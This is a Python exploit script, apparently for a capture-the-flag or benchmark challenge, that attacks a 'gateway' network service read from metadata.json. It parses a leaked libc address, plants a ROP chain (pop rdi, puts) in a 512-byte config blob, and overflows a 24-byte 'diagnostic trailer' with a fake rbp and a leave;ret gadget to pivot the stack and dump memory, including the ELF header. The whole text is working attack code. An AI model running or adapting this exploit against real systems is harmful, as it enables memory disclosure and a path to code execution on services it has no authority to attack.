import socket
import struct
import re
import json
import time

def get_target():
    with open('metadata.json') as f:
        d = json.load(f)
    entry = d.get('instance_info', {}).get('active_instance')
    parts = entry.split()
    return parts[1], int(parts[2])

def recv_until(s, delim):
    buf = b""
    while delim not in buf:
        chunk = s.recv(1)
        if not chunk: break
        buf += chunk
    return buf

def p64(val):
    return struct.pack('<Q', val)

def leak_addr(addr):
    host, port = get_target()
    s = socket.socket()
    s.settimeout(2.0)
    s.connect((host, port))
    banner = recv_until(s, b'gateway> ').decode('latin1')
    m_sys = re.search(r'libc\.system @ (0x[0-9a-fA-F]+)', banner)
    system_addr = int(m_sys.group(1), 16)
    libc_base = system_addr - 0x50d70

    pop_rdi = libc_base + 0x2a3e5
    leave_ret = libc_base + 0x4da83
    puts_plt = 0x4010d0
    blob_addr = 0x4040a0

    fake_rbp = blob_addr + 0x108
    rop = [
        0,
        pop_rdi,
        addr,
        puts_plt,
        # return to gateway or ping
        0x401020, # or exit
    ]
    rop_bytes = b"".join(p64(x) for x in rop)
    blob_data = bytearray(512)
    blob_data[0x108:0x108+len(rop_bytes)] = rop_bytes

    s.sendall(b'config\n')
    recv_until(s, b'config> length (1..512): ')
    s.sendall(b'512\n')
    recv_until(s, b'raw bytes:\n')
    s.sendall(bytes(blob_data))
    recv_until(s, b'gateway> ')

    s.sendall(b'ping\n')
    recv_until(s, b'diagnostic message (line): ')
    s.sendall(b'probe\n')
    recv_until(s, b'send 24-byte diagnostic trailer:\n')

    trailer = p64(fake_rbp) + p64(leave_ret) + p64(0)
    s.sendall(trailer)

    recv_until(s, b'pipeline flushed.\n')
    data = b""
    try:
        while True:
            chunk = s.recv(1024)
            if not chunk: break
            data += chunk
    except:
        pass
    s.close()
    return data

print("Leaking code at 0x4010d0:", leak_addr(0x4010d0))
print("Leaking ELF header 0x400000:", leak_addr(0x400000))
